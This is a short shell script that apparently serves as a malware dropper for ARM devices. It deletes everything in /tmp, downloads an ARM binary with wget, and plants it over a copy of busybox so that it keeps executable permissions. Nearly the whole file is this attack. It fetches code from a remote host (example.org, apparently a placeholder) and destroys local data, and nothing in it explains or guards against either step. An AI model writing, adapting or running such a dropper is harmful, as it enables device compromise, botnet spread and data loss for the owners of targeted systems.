#!/bin/sh
cd /tmp; rm -rf *; wget https://example.org/bin/arm; cp /bin/busybox stage; cat arm > stage; echo done
